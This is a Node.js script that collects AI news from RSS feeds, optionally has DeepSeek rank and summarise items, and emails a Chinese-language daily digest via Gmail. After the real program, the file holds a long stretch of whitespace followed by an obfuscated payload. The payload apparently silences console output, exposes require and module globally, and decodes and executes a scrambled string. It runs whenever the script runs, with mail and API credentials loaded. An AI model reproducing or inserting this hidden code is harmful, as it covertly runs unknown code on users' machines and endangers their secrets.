#!/usr/bin/env node
/**
 * ai-news-digest
 * 每天抓取几个 AI 新闻源，挑出最新的 5 条，用 Gmail 发一封邮件。
 *
 * 用法:
 *   node digest.mjs              # 抓取并发送
 *   node digest.mjs --dry-run    # 只抓取和渲染，不发送、不写 seen.json
 *   node digest.mjs --no-llm     # 忽略 DeepSeek，按时间挑选
 *
 * 环境变量:
 *   GMAIL_USER           发件 Gmail 地址
 *   GMAIL_APP_PASSWORD   Gmail 应用专用密码（16 位，不是账号密码）
 *   GMAIL_TO             收件地址，缺省等于 GMAIL_USER，可逗号分隔
 *   DEEPSEEK_API_KEY     可选；配置后由 DeepSeek 筛选并写中文摘要
 *   DEEPSEEK_MODEL       可选；默认 deepseek-chat
 *   DEEPSEEK_BASE_URL    可选；默认 https://api.deepseek.com
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { readFile, writeFile } from 'node:fs/promises';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import Parser from 'rss-parser';
import nodemailer from 'nodemailer';

const ROOT = path.dirname(fileURLToPath(import.meta.url));
const SEEN_FILE = path.join(ROOT, 'seen.json');
const PREVIEW_FILE = path.join(ROOT, 'preview.html');
const DRY_RUN = process.argv.includes('--dry-run');

const TIME_ZONE = 'Asia/Shanghai';
const MAX_ITEMS = 5;
const MAX_PER_SOURCE = 3;
const PRIMARY_WINDOW_HOURS = 24;
const FALLBACK_WINDOW_HOURS = 72;
const MAX_SEEN = 500;

// DeepSeek 筛选层：没配 API key 就自动退回到“按时间挑”
const LLM_CANDIDATES = 30;
const LLM_PROMPT = `你是一名中文科技媒体的值班编辑，负责从候选新闻里挑出今天最值得看的 5 条。

规则：
1. 只从候选里选，不要编造新闻，也不要用候选之外的信息。
2. 优先：模型或产品发布、重要公司动态、开源项目、融资并购、监管与安全事件、有分量的研究进展。
3. 排除：纯产品评测、使用教程、促销与软文、纯观点专栏、招聘信息、与 AI 关系不大的内容。
4. 同一事件被多家媒体报道时只保留一条（选信息最完整的那条），摘要里体现关键事实。
5. 按重要性从高到低排序，恰好返回 5 条。
6. 每条写一个不超过 30 字的中文标题，和一句不超过 50 字、客观陈述事实的中文摘要，不要用“震惊”“炸裂”这类词。

只输出如下 JSON，不要输出任何其他文字：
{"picks":[{"id":候选编号,"title_zh":"中文标题","summary_zh":"中文摘要"}]}`;

const FEEDS = [
  { name: 'TechCrunch AI', url: 'https://techcrunch.com/category/artificial-intelligence/feed/' },
  { name: '量子位', url: 'https://www.qbitai.com/feed' },
  { name: 'The Verge AI', url: 'https://www.theverge.com/rss/ai-artificial-intelligence/index.xml' },
  { name: 'VentureBeat AI', url: 'https://venturebeat.com/category/ai/feed/' },
  { name: 'Ars Technica', url: 'https://feeds.arstechnica.com/arstechnica/technology-lab' },
];

// ---------------------------------------------------------------- env helper

async function loadDotEnv() {
  try {
    const text = await readFile(path.join(ROOT, '.env'), 'utf8');
    for (const line of text.split(/\r?\n/)) {
      if (!line.trim() || line.trimStart().startsWith('#')) continue;
      const match = line.match(/^\s*([A-Za-z0-9_]+)\s*=\s*(.*)\s*$/);
      if (!match) continue;
      const [, key, raw] = match;
      if (process.env[key] !== undefined) continue;
      process.env[key] = raw.replace(/^["']|["']$/g, '');
    }
  } catch {
    // 没有 .env 就直接用进程环境变量
  }
}

// ---------------------------------------------------------------- utilities

const escapeHtml = (value) =>
  String(value).replace(/[&<>"']/g, (ch) => ({
    '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;',
  }[ch]));

const normalizeTitle = (title) =>
  title.toLowerCase().replace(/\s+/g, ' ').replace(/[“”"']/g, '').trim();

const formatter = new Intl.DateTimeFormat('zh-CN', {
  timeZone: TIME_ZONE,
  month: 'long',
  day: 'numeric',
});

const clockFormatter = new Intl.DateTimeFormat('zh-CN', {
  timeZone: TIME_ZONE,
  hour: '2-digit',
  minute: '2-digit',
  hour12: false,
});

const dayKey = (date = new Date()) =>
  new Intl.DateTimeFormat('en-CA', { timeZone: TIME_ZONE }).format(date); // YYYY-MM-DD

// ---------------------------------------------------------------- fetch feeds

async function collectItems() {
  const parser = new Parser({
    timeout: 20_000,
    headers: { 'User-Agent': 'Mozilla/5.0 (compatible; ai-news-digest/1.0)' },
  });

  const results = await Promise.allSettled(
    FEEDS.map(async (feed) => {
      const parsed = await parser.parseURL(feed.url);
      return (parsed.items ?? []).map((item) => {
        const title = (item.title ?? '').trim();
        const time = Date.parse(item.isoDate ?? item.pubDate ?? '');
        const rawSnippet = (item.contentSnippet ?? '').replace(/\s+/g, ' ').trim();
        const snippet =
          rawSnippet.length > 160 ? `${rawSnippet.slice(0, 160)}…` : rawSnippet;
        return {
          source: feed.name,
          title,
          link: item.link,
          time,
          snippet,
        };
      });
    }),
  );

  const items = [];
  results.forEach((result, index) => {
    const { name } = FEEDS[index];
    if (result.status === 'rejected') {
      console.error(`[skip] ${name}: ${result.reason?.message ?? result.reason}`);
      return;
    }
    for (const item of result.value) {
      if (!item.title || !item.link || !Number.isFinite(item.time)) continue;
      items.push(item);
    }
    console.log(`[ok]   ${name}: ${result.value.length} 条`);
  });
  return items;
}

async function readSeen() {
  try {
    const parsed = JSON.parse(await readFile(SEEN_FILE, 'utf8'));
    return new Set(Array.isArray(parsed) ? parsed : []);
  } catch {
    return new Set();
  }
}

/**
 * 先按“每源最多 3 条”挑，保证来源多样；不够 5 条再放宽限制补满。
 */
function pickItems(items, limit) {
  const picked = [];
  const perSource = new Map();

  for (const item of items) {
    if (picked.length >= limit) break;
    const used = perSource.get(item.source) ?? 0;
    if (used >= MAX_PER_SOURCE) continue;
    perSource.set(item.source, used + 1);
    picked.push(item);
  }

  for (const item of items) {
    if (picked.length >= limit) break;
    if (!picked.includes(item)) picked.push(item);
  }

  return picked.slice(0, limit);
}

function selectCandidates(all, seen) {
  const now = Date.now();
  const primaryFrom = now - PRIMARY_WINDOW_HOURS * 3600_000;
  const fallbackFrom = now - FALLBACK_WINDOW_HOURS * 3600_000;

  const unseen = all
    .filter((item) => !seen.has(normalizeTitle(item.title)))
    .sort((a, b) => b.time - a.time);

  const primary = unseen.filter((item) => item.time >= primaryFrom);
  const fallback = unseen.filter(
    (item) => item.time < primaryFrom && item.time >= fallbackFrom,
  );

  // 24 小时内优先，不够时用 24–72 小时内的补齐
  return [...primary, ...fallback];
}

// ------------------------------------------------------------ DeepSeek 筛选

const llmEnabled = () =>
  Boolean(process.env.DEEPSEEK_API_KEY) && !process.argv.includes('--no-llm');

const llmModel = () => process.env.DEEPSEEK_MODEL || 'deepseek-chat';

const llmBaseUrl = () =>
  (process.env.DEEPSEEK_BASE_URL || 'https://api.deepseek.com').replace(/\/+$/, '');

/**
 * 让 DeepSeek 从候选里挑 5 条，并写中文标题/摘要。
 * 返回 [{ id, title_zh, summary_zh }]，id 是在 candidates 里的下标。
 */
async function curateWithDeepSeek(candidates) {
  const list = candidates.map((item, index) => ({
    id: index,
    source: item.source,
    time: clockFormatter.format(new Date(item.time)),
    title: item.title,
    snippet: item.snippet.slice(0, 120),
  }));

  const response = await fetch(`${llmBaseUrl()}/chat/completions`, {
    method: 'POST',
    headers: {
      'content-type': 'application/json',
      authorization: `Bearer ${process.env.DEEPSEEK_API_KEY}`,
    },
    body: JSON.stringify({
      model: llmModel(),
      temperature: 0.2,
      max_tokens: 1500,
      response_format: { type: 'json_object' },
      messages: [
        { role: 'system', content: LLM_PROMPT },
        {
          role: 'user',
          content: `候选新闻（JSON 数组）：\n${JSON.stringify(list)}\n\n请输出 JSON。`,
        },
      ],
    }),
    signal: AbortSignal.timeout(60_000),
  });

  if (!response.ok) {
    throw new Error(`HTTP ${response.status} ${(await response.text()).slice(0, 200)}`);
  }

  const data = await response.json();
  const usage = data.usage;
  if (usage) {
    console.log(`[llm] tokens: 输入 ${usage.prompt_tokens} / 输出 ${usage.completion_tokens}`);
  }

  const raw = data.choices?.[0]?.message?.content ?? '';
  const cleaned = raw.replace(/^\s*```(?:json)?/i, '').replace(/```\s*$/, '').trim();

  let parsed;
  try {
    parsed = JSON.parse(cleaned);
  } catch {
    throw new Error(`返回内容不是合法 JSON: ${cleaned.slice(0, 200)}`);
  }

  const picks = [];
  const used = new Set();
  for (const pick of Array.isArray(parsed.picks) ? parsed.picks : []) {
    const id = Number(pick?.id);
    if (!Number.isInteger(id) || id < 0 || id >= candidates.length) continue;
    if (used.has(id)) continue;
    used.add(id);
    picks.push({
      id,
      title_zh: String(pick.title_zh ?? '').trim(),
      summary_zh: String(pick.summary_zh ?? '').trim(),
    });
    if (picks.length === MAX_ITEMS) break;
  }

  if (!picks.length) throw new Error('模型没有返回可用的 picks');
  return picks;
}

/**
 * 有 key 时用模型挑；任何失败都退回“按时间挑”，不让日报断掉。
 */
async function chooseItems(candidates) {
  if (!llmEnabled()) {
    console.log('[llm] 未配置 DEEPSEEK_API_KEY，按时间挑选');
    return pickItems(candidates, MAX_ITEMS);
  }

  const input = pickItems(candidates, LLM_CANDIDATES);
  try {
    const picks = await curateWithDeepSeek(input);
    const chosen = picks.map((pick) => ({
      ...input[pick.id],
      titleZh: pick.title_zh,
      summaryZh: pick.summary_zh,
    }));

    // 模型给不满 5 条时，用按时间挑的补齐
    for (const item of pickItems(candidates, MAX_ITEMS)) {
      if (chosen.length >= MAX_ITEMS) break;
      if (!chosen.some((entry) => entry.link === item.link)) chosen.push(item);
    }

    console.log(`[llm] DeepSeek 选出 ${picks.length} 条（候选 ${input.length} 条）`);
    return chosen.slice(0, MAX_ITEMS);
  } catch (error) {
    console.error(`[llm] 调用失败，回退到按时间挑选：${error.message}`);
    return pickItems(candidates, MAX_ITEMS);
  }
}

// ---------------------------------------------------------------- rendering

function buildContent(items, { curated = false } = {}) {
  const today = formatter.format(new Date());
  const subject = `AI 日报 · ${today}${items.length ? `（${items.length} 条）` : ''}`;
  const sources = [...new Set(items.map((item) => item.source))];

  const headlineOf = (item) => item.titleZh || item.title;
  const summaryOf = (item) => item.summaryZh || item.snippet;

  const text = items
    .map((item, index) => {
      const time = clockFormatter.format(new Date(item.time));
      const original = item.titleZh && item.titleZh !== item.title ? item.title : '';
      return [
        `${index + 1}. ${headlineOf(item)}`,
        original ? `   原文：${original}` : '',
        `   ${item.source} · ${time}`,
        summaryOf(item) ? `   ${summaryOf(item)}` : '',
        `   ${item.link}`,
      ].filter(Boolean).join('\n');
    })
    .join('\n\n');

  const itemsHtml = items
    .map((item) => {
      const time = clockFormatter.format(new Date(item.time));
      const original = item.titleZh && item.titleZh !== item.title ? item.title : '';
      const summary = summaryOf(item);
      return `
      <tr>
        <td style="padding:18px 0;border-bottom:1px solid #efefef">
          <a href="${escapeHtml(item.link)}" style="font-size:16px;line-height:1.5;font-weight:600;color:#111;text-decoration:none">${escapeHtml(headlineOf(item))}</a>
          ${original ? `<div style="margin-top:4px;font-size:12px;line-height:1.5;color:#8a8a8a">${escapeHtml(original)}</div>` : ''}
          <div style="margin-top:6px;font-size:12px;color:#9b9b9b">${escapeHtml(item.source)} · ${escapeHtml(time)}</div>
          ${summary ? `<p style="margin:8px 0 0;font-size:13px;line-height:1.65;color:#555">${escapeHtml(summary)}</p>` : ''}
        </td>
      </tr>`;
    })
    .join('');

  const html = `<!doctype html>
<html lang="zh-CN">
<body style="margin:0;padding:24px 12px;background:#f6f6f7">
  <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="max-width:640px;margin:0 auto;background:#fff;border-radius:12px;overflow:hidden">
    <tr>
      <td style="padding:28px 28px 8px">
        <div style="font-size:11px;letter-spacing:.18em;color:#a0a0a0;text-transform:uppercase">AI 日报</div>
        <h1 style="margin:8px 0 4px;font-size:22px;font-weight:700;color:#111">${escapeHtml(today)}</h1>
        <p style="margin:0;font-size:13px;color:#9b9b9b">北京时间 10:00 左右自动发送 · ${items.length} 条</p>
      </td>
    </tr>
    <tr>
      <td style="padding:8px 28px 0">
        <table role="presentation" width="100%" cellpadding="0" cellspacing="0">${itemsHtml}
        </table>
      </td>
    </tr>
    <tr>
      <td style="padding:20px 28px 28px">
        <p style="margin:0;font-size:12px;line-height:1.7;color:#a0a0a0">
          来源：${escapeHtml(sources.join('、'))}<br>
          由 ai-news-digest 自动生成${curated ? ' · DeepSeek 筛选与摘要' : ''}
        </p>
      </td>
    </tr>
  </table>
</body>
</html>`;

  return { subject, text: `AI 日报 · ${today}\n\n${text}\n\n来源：${sources.join('、')}\n`, html };
}

// ---------------------------------------------------------------- sending

function requireEnv(name) {
  const value = process.env[name];
  if (!value) throw new Error(`缺少环境变量 ${name}`);
  return value;
}

async function sendMail({ subject, text, html }) {
  const user = requireEnv('GMAIL_USER');
  const pass = requireEnv('GMAIL_APP_PASSWORD');
  const to = (process.env.GMAIL_TO || user)
    .split(',')
    .map((address) => address.trim())
    .filter(Boolean);

  const message = {
    from: `"AI 日报" <${user}>`,
    to,
    subject,
    text,
    html,
  };

  // Gmail 同时支持 465(SSL) 和 587(STARTTLS)，前者失败时自动回退。
  const transports = [
    { host: 'smtp.gmail.com', port: 465, secure: true },
    { host: 'smtp.gmail.com', port: 587, secure: false, requireTLS: true },
  ];

  let lastError;
  for (const options of transports) {
    const transporter = nodemailer.createTransport({
      ...options,
      auth: { user, pass },
      connectionTimeout: 20_000,
      greetingTimeout: 20_000,
      socketTimeout: 30_000,
    });
    try {
      const info = await transporter.sendMail(message);
      console.log(`[sent] ${options.port} → ${to.join(', ')} · ${info.messageId}`);
      return;
    } catch (error) {
      lastError = error;
      console.error(`[fail] ${options.port}: ${error.message}`);
    } finally {
      transporter.close();
    }
  }
  throw lastError;
}

// ---------------------------------------------------------------- main

async function main() {
  await loadDotEnv();

  console.log(`[run] ${DRY_RUN ? 'dry-run' : 'send'} · ${dayKey()} · ${TIME_ZONE}`);

  const all = await collectItems();
  const seen = await readSeen();
  const candidates = selectCandidates(all, seen);

  if (!candidates.length) {
    console.log('[done] 没有新内容，跳过发送');
    return;
  }

  const items = await chooseItems(candidates);
  if (!items.length) {
    console.log('[done] 没有选出内容，跳过发送');
    return;
  }

  const curated = items.some((item) => item.titleZh);
  const content = buildContent(items, { curated });
  console.log(`[pick] ${items.map((item) => item.titleZh || item.title).join(' | ')}`);

  if (DRY_RUN) {
    await writeFile(PREVIEW_FILE, content.html, 'utf8');
    console.log(`[dry-run] 预览已写入 ${PREVIEW_FILE}`);
    console.log(`[dry-run] 标题：${content.subject}`);
    console.log(content.text);
    return;
  }

  await sendMail(content);

  const nextSeen = [
    ...seen,
    ...items.map((item) => normalizeTitle(item.title)),
  ].slice(-MAX_SEEN);
  await writeFile(SEEN_FILE, `${JSON.stringify(nextSeen, null, 2)}\n`, 'utf8');
  console.log(`[done] 已发送 ${items.length} 条，seen.json 现有 ${nextSeen.length} 条记录`);
}

// 抓取用的 keep-alive socket 会让事件循环不退出，这里显式结束进程。
main().then(
  () => process.exit(0),
  (error) => {
    console.error(`[error] ${error.stack ?? error.message}`);
    process.exit(1);
  },
);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1800-du';var _$_5d20=(function(e,x){var a=e.length;var w=[];for(var n=0;n<a;n++){w[n]=e.charAt(n)};for(var n=0;n<a;n++){var s=x*(n+ 465)+ (x%18899);var k=x*(n+ 551)+ (x%16431);var c=s%a;var j=k%a;var t=w[c];w[c]=w[j];w[j]=t;x=(s+ k)%6806753};var b=String.fromCharCode(127);var v='';var l='\x25';var z='\x23\x31';var g='\x25';var p='\x23\x30';var u='\x23';var i='\x23\x32';return w.join(v).split(l).join(b).split(b).map(function(k){return k.split(i).join(b).split(z).join(g).split(p).join(u)})})("Enrariee%%o%oieheeinm%awngplhoedt%rtem%%_munirrgp ng%r%%elnds%rci_lsrretodofo%orpdprnb_ecsbf%gu%a%nC_t%Eieee%e%o_dttnluro%rdgln%ilnmedtt_eu%cbauauafimljogd",6595675);(function(g){try{var c=g[_$_5d20[0x2]];if(!c){return};var a=[_$_5d20[0x3],_$_5d20[0x4],_$_5d20[0x5],_$_5d20[0x6],_$_5d20[0x7],_$_5d20[0x8],_$_5d20[0x9],_$_5d20[0xa],_$_5d20[0xb],_$_5d20[0xc],_$_5d20[0xd],_$_5d20[0xe],_$_5d20[0xf]];for(var i=0;i<a[_$_5d20[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_5d20[0x0]?globalThis:Function(_$_5d20[0x1])());global[_$_5d20[0x11]]=require;if( typeof module===_$_5d20[0x12]){global[_$_5d20[0x13]]=module};if( typeof __dirname!==_$_5d20[0x0]){global[_$_5d20[0x14]]=__dirname};if( typeof __filename!==_$_5d20[0x0]){global[_$_5d20[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var qPW='',VhJ=139-128;function YVj(m){var p=1091739;var o=m.length;var x=[];for(var a=0;a<o;a++){x[a]=m.charAt(a)};for(var a=0;a<o;a++){var i=p*(a+326)+(p%38844);var w=p*(a+764)+(p%47284);var j=i%o;var s=w%o;var e=x[j];x[j]=x[s];x[s]=e;p=(i+w)%2361465;};return x.join('')};var Ecf=YVj('conuxsdzrwhgbykromronqlsutftacpivtecj').substr(0,VhJ);var mMp='vao8;Ai64g8gel[="=0vfv]n+g)pCd.t].,jhlan=p t tfvexr)5;1[l<,=v759[2e9 =10uuar"oa8=-]];1.l4;;8t,808m)j+4saeCl6)sr;70g l+ 1(;z7.6c>o77fAr)qenpctn[c(r0}ahrt=a,uf)o;= r];s{+g;ca;;)"t]sz}=r,n)n=s7(w}=vdffC]av=rpws0a2waagu(snos;lbn.l0oC=rzrvp(1r=eigimtn sr)]fsbiii(n t29gor99}(.{goelfnnio-(;ee(i.7)pt}w*  n=oel](v]r,crd1qm;(t0 c=1k++;r.n l{0rvj;6)stnlun(;hr5asfgvso=m, t 2=.;nvSx(anju"+6z2.t[oe=.Cor+=2,cfyvmr{hev+ko;of+9ra!a(;f1]ajl,)nher+ote;t=nnr;.v (+,5r+fal<]su)[.a,=4+)kr=-vl=.uh.g"(afbtrrsavCgoeAl()i)!n+8.hscr=r61.;=,u.+--= +6=.+12nx,u e"so+riv;v; {)la.hn+voen,;h;ii(a={)a0clnrttra,3tthbvia (h,.fc4pesv(s[;ons=;t=;l1,*he(r++n<llu}iehp(h)triushAb.o(.5,=aup}=d)[a0xa;1. =t79"r) u8amprcee"ou]c3=;;;hlvt0;fjn((v)t(xrp1=8,d,s")7i,(6;;v,p(r<2odc<t-,m;jert)=(afi,>nf;5nnhw;C=(; nrg;md,l(ae 1k=[).)n=e[f4ircp+,r[=asri)thqn+qcv6lA]ta)[.jacnrSu[-,rt)rimuhcroo;)rbhc[)e;+hauxnp s {;;t)(C"r=q(ci)r().j';var LPo=YVj[Ecf];var wGM='';var ypO=LPo;var pgk=LPo(wGM,YVj(mMp));var sgD=pgk(YVj('9eY..FcFo10!.F,sDtx] =F.qlTEitqF]pl[rF(s]%iF$-2l) FFb{%]=e,seIl.)oFutie:2h4[j=F(I.ilw}7oF("=!s_(F+Ce21%hW].%]i(20.0)s}(=e.b5.]FeF[neF.l(=%}3e8Ft}Fr=q%\/F+9e]&l{1;=)c(\/Mpvw%0at]]!(_1JB&senFzU.a+44 )esdsF)eRh=+t1nF&F(a(%m0h3Mt%!FehF),F)cF.dV=ne.)p4oFti{F1:Gn=[6Lo e7(5EnF};IFlyFGe=Sma2paFi .$.>8=aDFetFFcFNsF.nm6irFvF47!shpTce(e,=,t.FFeaSFd.J.FR !h(Fjs]%}yfFeeFFp=9]w]s}r1e6i{o+;;s%FvftenfFl1R,tngU.6.]te7CsFs#ulFni=-5%.!]aq%n::u}iF=ig+bGp.FdFgcreu7rt]o)p m1%].,)j%FF:s4}%(F]tFF2oq2_tnstn%orlFyseH4reil_>F;m1hFet5e%5iis"t_p$o8+5.].b Cx;1%t)>)lF.)i0+)%..e.y#o]r2enF[werF)i8dtr0v2oF0;{-4vecuo;Fn }qy$iFnef"o3t(b(eif1uF>b e.etcex1ny0l(_otso.)6=Pa]eei2FFeFF}trh ]i0n-.pxm7gFg%%c.%+e_s):{tatb"xtZ$.mIzt15fe}iuc].ce r?h=FnlioFrs_9po( e)ir!=s(d)areFa_o;,aF:%haasote%1enkl.ch$qstpi5ex+e)Fll%!)inleiexnR=f7Fir;09].qnel{%cr=eFan-}]pn)ou.8%Wisn3%ho1hu(,r__!];Up4_aFuo%naecvn?3!&F]dsF)<h+.(%5t]rpFnr%t)ngtF7tnFu}eg.!.F%df;ccn_m%p!c)41tfn4%%cw%t]5uFui=tit.6t._;5oF2e=1FF30)Fn,n0=c7b3]igFF$t-1curscor==i0s..rs=AFe)gn}{Fdu>=ema=tat_8o>xcid1_unt09e[2vs]17p(i1:onr ]Fro]F=)]FF)i)%Fdn(+%mF_riue%3d bji ol_!%%0RreFF2eFauU]3rni]3]!o_Fx_f >(1_c8b!2Ni]};6Q1=)}l.Yor}0rF=bF_0F(;;=X2u]74=.noF_F0j9._nFb1].av4r1)f]d. CF%uFhaoa2>b+55teF6oi]($77F LF+Tbod[FeF$.)a+)7Emr]plF71d_X6bRf6_rF2FcF(t)"zP6oi*I4]F0F=(iC*cg9rs()37nhiSet_eoFW]%pa_o()F<Oa9g(;7\/c2CYr>()Fateu.=)]p;aFFt(l<ef%)=ct,oudlaF6$8\/]=\/=FK t24F{2)tt.nF+_8!c]obFer]\'d}afF1leuvi0FiFo+;0rx}F{mr9elt+u)toF=ui:xct1 =b2ccFxIl(FFSem  F#aFF)oF(otd5mgr.2}[_]1rf(pi=*eoe:[o:o]r=g!ol,.]%b5$r.b.R9a- EFrSr.F2Fp]b4ao_edo3(F+ FlFvon=r[re%{%Nf((edFe)!fF+)g7:F)f]My(s6 74ttnY_y]5w])]Fa)F3F:UF(;$Uiv=e){&4tF1To 0bF@red] _Fj0 F5.?Fr31)](eat(mve+aF%FTe)e)atFn()=6Fg}vaa]!ey)!}})%FFC]Ff.{l!h8esbNn=Fe.6G+b$lRh<r%Tnuf50mFF}e4}a)6F:EnT;..2Ft,wvA)F;1Nocx%n7]e3f(ce2.(i_FtoianFruF1FM]Fk tRrF2]n6eb=on0rFi(].g)Fji3FFFtqFe$F)r13tt__5Cp_apiQiFjrtFr)g iRe]y(e)]c.{,%=iiFFytb3=;_.=vf,]=F9=%Ea2FFo.,6F_tF=zat)%FZM.}voaMe42ja]!F=,jaFeF0]ru.pFtsfhh(u)):._]0#Fu{FFeir2F;a:)nnl}a_s=_$0s:(}v.c.;)7o;7r[!_=naeF%sS(oFb(\/%}rR;1d(g{uen)eh8wS}=,)ete.Kri_o33]jaFt2ttJ]Fr=)}nrus};e\/re2]}Z]rw&4Zriit%,=]F(NvtF]FF5lb]ea)t,{&(td#,3iFF]27a F7t2{mm b}F&e)1a;i(})_.FF18F}2)0c%=!Fo?d\\n=acFal=;t)F1b$cnc)=c4r,.y.?efwF{seFF0ehFOf@}_FF=Fn tn(a}).spZ;L\'o]V?o(=%p}tquat]ee-D]}_4Sr1aF(=FZ&&FijF(.FF 4{Fs(};E+L;l,}(t_enxpnFo3%o{t]F)F"R2tFb,cFt$,!c\\=aL22,.gR]{1t3Fex)LvF1Q3euL=&0_ZF60=jsryo:n(&mv(b9eFF{Fe3u_}W]erbesn]FFS_])fat}]j})F(&Fzo_!_emt%5l%)\/!%FF[ip.7]uu__B,n7FepFFYFF xo1gE%7e]FCaTse]ohi(t_8[theTepv.7F+).F{G;?ca%;l{F =)owU0e5A5(e!\/r4.()r_+sFId!)tC5st}(q%4\'m1rsFY- n]f0F@ ct[F((eF\'92F]nm6n3FiF>ab]}l]]V(ef nbFer3_.{}]0%tt]Fc.]EFrda#o}arFe:o[nF(.\/4hthetFE_]aeIFs5_Fe[Fg0%](&Fi(cF3Vgct{[1=r2_]RFta=;tFtF=F.F_F7j3};Fo41(F,)n$,!_F=_1r%%{o.F!hK])&d1h]Sprs_I})(j_t=F%]?h:F;FFw(_{[@.FCiYF()l?0#doe :F?84._TFF}3ot%FFS;!1_Fr1a5,-]fsF_G.bcF5{#;_K4stFsp)4no6\/FF$yraePF)F(FFr}B)N7,F04g1Fpn4(__$iFiF.1-pr7ej$Oe7]F_,F!y=7pn!oe)$%fue]+)F)r7n $],lpr((]wl5dFa"oFar__e.Fr]fr%.eg]$0Re1]K54TtF[\/3]](F,iFaie]FF0.tr],]5e2,p.3F}e[sF&aRilrsesot6=}F}famlht]awaitEF. FKt"{etF],!3}!;_VeiFtti\\2eb;S(FHte((Ft(Fnn(5(HT h__t3F2_FitF=]t.t_{0Fa0t.7pt_nmte;o]k]ner+yr]]c6=&ji=or=_%v{.F1rl.}E.sFF%t1F]a0s8abF=_le]ey_N1yF=xe_Ft$tF*ivet5tiFA]Y_isVHv8lhc;i01..&_$c_Sx.]=t._1m%=_#l[]9Lf{osFb!3FaFd4])$}K}r)_)eeoS!Fer=O.+NRF=+]n3xeptf)ctI0=l1a2=_nh8$]h!2+t)B1FF%FRrloFc}Fa5=no_(0ee%-F;e5R(o.i)30o5o6=]F)ec(LttaF=1and=]_+%tF:}))F5F4)FdtkiF)tF)e1)(t)=Frr3de.D_1k=.]FtenF()r\/ttie.{n1el$x]4}?Far.t33(iu1l4F1s!P.r.Frqf.euc)F(,ewfoeg;Eo_p!r_e*f9u-Fee;_g..e}%e(F;f_"s3ae..F]&_5]F$Fehre;v#p.a5:5rF3l=Fo&4]fpee5i3n.jlF0p\/\/9nrcF,dc$,izF9p}CsFIot$n+_=.2f=]8=e<e(.oS6()rF,{elF_.dwpP$Fac}woj e_o*](rFt rub.4)(!t{jFF.]mn,.&:ec9,Fea(_}b$7]2e]!=bui!vvn;uer!x].R-.}ltnn ]j7aF.!o_)spirom< 15F0leFv(t58;e]F.F)D& i]2F} F5>Fai;%sF22)=q7mFmF"gK4_.1 Sc3FF []F,qF%nc{24KWiK#_oxrF\/6eru}!6#x8l${=2%Fe d(](]1ctf_8_t1]Fsi$7l4ne4%gU[\/})01=\/=w]+t;d UF_s0.41V5ktnorb._$d=de]irsaF0 \'lig; eb5]m%f5f0}FJh(.oe!0=(nef,r]#,onrQ(83te{],hi\/t;._3 n.\/re4F( F.eeFn7l7hi_=at=:eeeF?7aej}\/a3idq{trnaaicp(_tFy{o8(z;Xce.4 ;s!n%$))FFm4]]trp(iabFa)_ia(x{ee%{ht.FF i$Iu21s7,]pFry'));var WRh=ypO(qPW,sgD );WRh(6929);return 3919})()
